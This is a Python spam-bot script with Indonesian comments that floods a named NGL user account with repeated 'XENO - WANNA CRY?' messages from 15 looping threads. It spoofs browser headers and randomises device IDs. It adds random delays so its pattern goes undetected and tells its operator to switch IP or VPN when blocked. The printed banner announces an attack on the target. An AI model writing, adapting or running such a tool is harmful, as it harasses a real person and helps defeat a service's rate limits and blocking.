import threading
import random
import time
import urllib.request
import urllib.parse

TARGET_USERNAME = "raaimoett2"

# LO COBA ENDPOINT YANG WORK TADI
API_URL = "https://ngl.link/api/submit"  # GANTI DENGAN YANG WORK DARI INSPECT ELEMENT LO

QUESTIONS = [
    "XENO - WANNA CRY?",
    "XENO - WANNA CRY? 2",
    "XENO - WANNA CRY? 3",
    "XENO - WANNA CRY? 4",
    "XENO - WANNA CRY? 5",
    "XENO - WANNA CRY? 6",
    "XENO - WANNA CRY? 7",
    "XENO - WANNA CRY? 8",
    "XENO - WANNA CRY? 9",
    "XENO - WANNA CRY? 10",
    "XENO - WANNA CRY? 11",
    "XENO - WANNA CRY? 12",
    "XENO - WANNA CRY? 13",
    "XENO - WANNA CRY? 14",
    "XENO - WANNA CRY? 15",
]

# HEADERS YANG LEBIH LENGKAP (BIAR KAYAK REQUEST DARI BROWSER ASLI)
HEADERS_LIST = [
    {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0",
        "Accept": "application/json, text/plain, */*",
        "Referer": f"https://ngl.link/{TARGET_USERNAME}",
        "Origin": "https://ngl.link",
    },
    {
        "User-Agent": "Mozilla/5.0 (Linux; Android 13) Mobile Safari/537.36 Chrome/120.0.0.0",
        "Accept": "application/json, text/plain, */*",
        "Referer": f"https://ngl.link/{TARGET_USERNAME}",
        "Origin": "https://ngl.link",
    }
]

def send_question():
    question = random.choice(QUESTIONS)
    headers = random.choice(HEADERS_LIST)
    
    data = urllib.parse.urlencode({
        "username": TARGET_USERNAME,
        "question": question,
        "deviceId": "".join(random.choices("abcdef0123456789", k=16))
    }).encode()
    
    req = urllib.request.Request(API_URL, data=data, method="POST")
    for key, value in headers.items():
        req.add_header(key, value)
    
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        print(f"[✓] {question[:20]}... | Status: {resp.getcode()}")
        return True
    except urllib.error.HTTPError as e:
        if e.code == 429:
            print(f"[⏳] Rate limit! Istirahat 5 detik...")
            time.sleep(5)
        elif e.code == 403:
            print(f"[🚫] Diblokir! Ganti IP/vpn...")
            time.sleep(10)
        else:
            print(f"[✗] HTTP {e.code}")
        return False
    except Exception as e:
        print(f"[✗] Error: {e}")
        return False

def worker():
    while True:
        send_question()
        # Delay random biar gak ketahuan pola
        time.sleep(random.uniform(3, 7))

print(f"🔥 Menyerang: {TARGET_USERNAME}")
print("Delay 3-7 detik biar awet...\n")

for i in range(15):
    threading.Thread(target=worker, daemon=True).start()

try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    print("\nBerhenti.")
